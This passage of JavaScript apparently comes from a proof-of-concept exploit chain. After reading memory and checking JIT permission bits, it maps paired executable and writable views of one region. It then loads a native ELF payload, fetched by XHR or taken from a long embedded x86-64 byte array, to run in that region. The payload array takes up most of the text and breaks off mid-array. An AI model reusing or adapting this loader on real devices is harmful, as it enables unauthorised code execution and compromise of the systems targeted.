      try { const b = read_memory(q.out3, 4, 'P738JWRA'); a82b = p738U32(b, 0); } catch (e) {}
      const w1 = rv('jwW1'), w2 = rv('jwW2');
      q.jitW1 = w1; q.jitW2 = w2; q.jitC1LoBack = lb >>> 0; q.jitC1HiBack = hb >>> 0; q.jitA82Back = a82b >>> 0;
      const hiByte = ((hb >>> 0) >>> 24) & 0xff;
      q.jitBitsOk = (w1 === 0 && w2 === 0 && (hiByte & 0x60) === 0x60 && (a82b & 0x80) !== 0);
      q.jxStep = 'create';
      q.phase = 'jit_exec';
      const hx = (x, n) => (x >>> 0).toString(16).padStart(n, '0');
      p738Sync('P738J2', `w1=${w1}|w2=${w2}|hiBefore=0x${hx(q.jitC1Hi, 8)}|hiAfter=0x${hx(hb, 8)}|b6f=0x${hx(hiByte, 2)}|bit61=${(hiByte & 0x20) ? 1 : 0}|bit62=${(hiByte & 0x40) ? 1 : 0}|a82=0x${hx(a82b, 8)}|exec80=${(a82b & 0x80) ? 1 : 0}|bitsOk=${q.jitBitsOk ? 1 : 0}|phase=${q.phase}|err=${err}`);
      return false;
    }
    if (ph === 'jit_exec') {
      const err = p738ReadErrno(v, q);
      const toVerify = () => { q.jitDone = true; q.jxStep = 'done'; q.phase = 'verify'; };
      if (q.jxStep === 'create') {
        q.jxExecFd = rv('jxCreate');
        if (q.jxExecFd >= 0) q.jxStep = 'alias'; else toVerify();
        p738Sync('P738JX', `step=create|execFd=${q.jxExecFd}|err=${err}|next=${q.jxStep}|phase=${q.phase}`);
        return false;
      }
      if (q.jxStep === 'alias') {
        q.jxWriteFd = rv('jxAlias');
        if (q.jxWriteFd >= 0) q.jxStep = 'map'; else toVerify();
        p738Sync('P738JX', `step=alias|execFd=${q.jxExecFd}|writeFd=${q.jxWriteFd}|err=${err}|next=${q.jxStep}|phase=${q.phase}`);
        return false;
      }
      if (q.jxStep === 'map') {
        q.jxRxAddr = rv('jxMapX'); q.jxRwAddr = rv('jxMapW'); q.jxTrunc = rv('jxTrunc');
        const rxOk = Number.isSafeInteger(q.jxRxAddr) && q.jxRxAddr > 0x1000 && q.jxRxAddr < 0x20000000000000;
        const rwOk = Number.isSafeInteger(q.jxRwAddr) && q.jxRwAddr > 0x1000 && q.jxRwAddr < 0x20000000000000;
        if (rxOk && rwOk) {
          try {
            let elfBytes = null;
            let elfSrc = 'embed';
            let elfErr = '';
            try {
              const x1 = new XMLHttpRequest();
              x1.open('GET', 'src/poc/probe738_payload.elf?t=' + Date.now(), false);
              x1.responseType = 'arraybuffer';
              x1.send(null);
              const st1 = x1.status;
              if ((st1 === 200 || st1 === 0) && x1.response && x1.response.byteLength === P738_ELF_LEN) {
                elfBytes = new Uint8Array(x1.response);
                elfSrc = 'xhrbuf';
              } else {
                elfErr = 'ab1:' + st1 + ':' + (x1.response && x1.response.byteLength !== undefined ? x1.response.byteLength : 'x');
              }
            } catch (e1) { elfErr = 'ab1:' + String((e1 && e1.message) || e1).slice(0, 36); }
            if (!elfBytes) {
              try {
                const x2 = new XMLHttpRequest();
                x2.open('GET', 'src/poc/probe738_payload.elf?t2=' + Date.now(), false);
                x2.overrideMimeType('text/plain; charset=x-user-defined');
                x2.send(null);
                const st2 = x2.status;
                const tt = x2.responseText;
                if ((st2 === 200 || st2 === 0) && typeof tt === 'string' && tt.length === P738_ELF_LEN) {
                  const out = new Uint8Array(tt.length);
                  for (let i = 0; i < tt.length; i++) out[i] = tt.charCodeAt(i) & 0xff;
                  elfBytes = out;
                  elfSrc = 'xhrtext';
                } else {
                  elfErr += '|tx2:' + st2 + ':' + (typeof tt === 'string' ? tt.length : 'x');
                }
              } catch (e2) { elfErr += '|tx2:' + String((e2 && e2.message) || e2).slice(0, 36); }
            }
            q.elfErr = elfErr.slice(0, 112);
            if (!elfBytes) { elfBytes = new Uint8Array([0x7f,0x45,0x4c,0x46,0x02,0x01,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x03,0x00,0x3e,0x00,0x01,0x00,0x00,0x00,0x20,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x40,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x08,0x17,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x40,0x00,0x38,0x00,0x03,0x00,0x40,0x00,0x10,0x00,0x0f,0x00,0x01,0x00,0x00,0x00,0x05,0x00,0x00,0x00,0x00,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0xd6,0x02,0x00,0x00,0x00,0x00,0x00,0x00,0xd6,0x02,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x10,0x00,0x00,0x00,0x00,0x00,0x00,0x01,0x00,0x00,0x00,0x06,0x00,0x00,0x00,0x00,0x10,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x80,0x03,0x00,0x00,0x00,0x00,0x00,0x00,0x80,0x03,0x00,0x00,0x00,0x00,0x00,0x18,0x04,0x00,0x00,0x00,0x00,0x00,0x00,0x60,0x04,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x10,0x00,0x00,0x00,0x00,0x00,0x00,0x02,0x00,0x00,0x00,0x06,0x00,0x00,0x00,0xa0,0x10,0x00,0x00,0x00,0x00,0x00,0x00,0xa0,0x80,0x03,0x00,0x00,0x00,0x00,0x00,0xa0,0x80,0x03,0x00,0x00,0x00,0x00,0x00,0x30,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x30,0x01,0x00,0x00,0x00,0x00,0x00,0x00,0x08,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x48,0x8d,0x04,0x37,0xc3,0x66,0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00,0x48,0x89,0xf0,0xff,0xe7,0x0f,0x0b,0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00,0x41,0x57,0x41,0x56,0x41,0x55,0x41,0x54,0x55,0x48,0x89,0xfd,0x53,0x48,0x83,0xec,0x38,0x48,0x8b,0x07,0x4c,0x8b,0x77,0x08,0x49,0x89,0x06,0x48,0x8b,0x47,0x48,0x48,0x89,0x44,0x24,0x28,0x48,0x8b,0x5c,0x24,0x28,0x48,0x85,0xdb,0x74,0x20,0xb8,0x01,0x00,0x00,0x00,0x31,0xdb,0x66,0x66,0x2e,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00,0x48,0x01,0xc3,0x48,0x83,0xc0,0x01,0x48,0x39,0x44,0x24,0x28,0x73,0xf2,0x48,0x89,0x5d,0x50,0x48,0x8b,0x7d,0x18,0xbe,0x14,0x00,0x00,0x00,0xe8,0x90,0xff,0xff,0xff,0x48,0x89,0x45,0x38,0x49,0x89,0xc4,0xe8,0xd4,0x01,0x00,0x00,0xbf,0x40,0x00,0x00,0x00,0x48,0x89,0x85,0x88,0x00,0x00,0x00,0x49,0x89,0xc5,0xe8,0xe0,0x01,0x00,0x00,0x48,0x89,0x45,0x70,0x49,0x89,0xc7,0x48,0x85,0xc0,0x0f,0x84,0xe0,0x00,0x00,0x00,0xba,0x40,0x00,0x00,0x00,0xbe,0x41,0x00,0x00,0x00,0x48,0x89,0xc7,0xe8,0xde,0x01,0x00,0x00,0xba,0x06,0x00,0x00,0x00,0x48,0x8d,0x35,0x02,0x02,0x00,0x00,0x4c,0x89,0xff,0xe8,0x9a,0x01,0x00,0x00,0x4c,0x89,0xff,0xe8,0xd2,0x01,0x00,0x00,0x48,0x89,0x44,0x24,0x10,0x41,0x80,0x3f,0x46,0x0f,0x84,0xc3,0x00,0x00,0x00,0x48,0xc7,0x44,0x24,0x08,0x00,0x00,0x00,0x00,0x4c,0x89,0xff,0xe8,0xc2,0x01,0x00,0x00,0x48,0x8b,0x44,0x24,0x10,0x48,0x8b,0x75,0x28,0x31,0xc9,0x31,0xff,0xba,0x30,0x0c,0x00,0x00,0x48,0x89,0x45,0x78,0x48,0x8b,0x44,0x24,0x08,0x48,0x89,0x85,0x80,0x00,0x00,0x00,0xe8,0x6b,0x01,0x00,0x00,0xbe,0x01,0x00,0x00,0x00,0x48,0x89,0x45,0x40,0x48,0x89,0x44,0x24,0x18,0x49,0x8b,0x06,0x48,0x89,0x45,0x10,0x48,0x8b,0x05,0x4f,0x7e,0x03,0x00,0x4c,0x8b,0x30,0x4c,0x89,0xf7,0xff,0x15,0x3b,0x7e,0x03,0x00,0x48,0xc7,0x45,0x68,0x01,0x00,0x00,0x00,0x48,0x89,0x45,0x60,0x48,0x89,0xc1,0x48,0x8b,0x45,0x30,0x4c,0x39,0xe8,0x40,0x0f,0x94,0xc6,0x4c,0x39,0xe0,0x0f,0x94,0xc0,0x40,0x84,0xc6,0x74,0x08,0x48,0x83,0x7c,0x24,0x18,0x00,0x74,0x60,0xb8,0xef,0xbe,0xad,0xde,0x48,0x83,0xc4,0x38,0x5b,0x5d,0x41,0x5c,0x41,0x5d,0x41,0x5e,0x41,0x5f,0xc3,0x66,0x90,0x48,0xc7,0x44,0x24,0x10,0x00,0x00,0x00,0x00,0x48,0xc7,0x44,0x24,0x08,0x00,0x00,0x00,0x00,0xe9,0x57,0xff,0xff,0xff,0x66,0x0f,0x1f,0x84,0x00,0x00,0x00,0x00,0x00,0x41,0x80,0x7f,0x04,0x45,0x0f,0x85,0x32,0xff,0xff,0xff,0x41,0x80,0x7f,0x05,0x00,0x0f,0x85,0x27,0xff,0xff,0xff,0x31,0xc0,0x41,0x80,0x7f,0x3f,0x41,0x0f,0x94,0xc0,0x48,0x89,0x44,0x24,0x08,0xe9,0x1c,0xff,0xff,0xff,0x48,0x39,0x5d,0x58,0x75,0x9a,0x48,0x8b,0x45,0x00,0x48,0x39,0x45,0x10,0x75,0x90,0x49,0x81,0xfe,0x78,0x56,0x34,0x12,0x75,0x87,0x48,0x81,0xf9,0x79,0x56,0x34,0x12,0x0f,0x85,0x7a,0xff,0xff,0xff,0x48,0x83,0x3d,0x38,0x81,0x03,0x00,0x00,0x0f,0x85,0x6c,0xff,0xff,0xff,0x48,0x83,0x3d,0x42,0x81,0x03,0x00,0x00,0x0f,0x85,0x5e,0xff,0xff,0xff,0x48,0x83,0x7d,0x70,0x00,0x0f,0x84,0x53,0xff,0xff,0xff,0x48,0x83,0x7c,0x24,0x10,0x05,0x0f,0x85,0x47,0xff,0xff,0xff,0xb8,0x45,0x4d,0x4f,0x48,0x48,0x83,0x7c,0x24,0x08,0x00,0x0f,0x85,0x3b,0xff,0xff,0xff,0xe9,0x31,0xff,0xff,0xff,0x0f,0x1f,0x80,0x00,0x00,0x00,0x00,0xff,0x35,0xb2,0x7c,0x03,0x00,0xff,0x25,0xb4,0x7c,0x03,0x00,0x0f,0x1f,0x40,0x00,0xff,0x25,0xb2,0x7c,0x03,0x00,0x68,0x00,0x00,0x00,0x00,0xe9,0xe0,0xff,0xff,0xff,0xff,0x25,0xaa,0x7c,0x03,0x00,0x68,0x01,0x00,0x00,0x00,0xe9,0xd0,0xff,0xff,0xff,0xff,0x25,0xa2,0x7c,0x03,0x00,0x68,0x02,0x00,0x00,0x00,0xe9,0xc0,0xff,0xff,0xff,0xff,0x25,0x9a,0x7c,0x03,0x00,0x68,0x03,0x00,0x00,0x00,0xe9,0xb0,0xff,0xff,0xff,0xff,0x25,0x92,0x7c,0x03,0x00,0x68,0x04,0x00,0x00,0x00,0xe9,0xa0,0xff,0xff,0xff,0xff,0x25,0x8a,0x7c,0x03,0x00,0x68,0x05,0x00,0x00,0x00,0xe9,0x90,0xff,0xff,0xff,0xff,0x25,0x82,0x7c,0x03,0x00,0x68,0x06,0x00,0x00,0x00,0xe9,0x80,0xff,0xff,0xff,0x46,0x4f,0x52,0x47,0x45,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x00,0x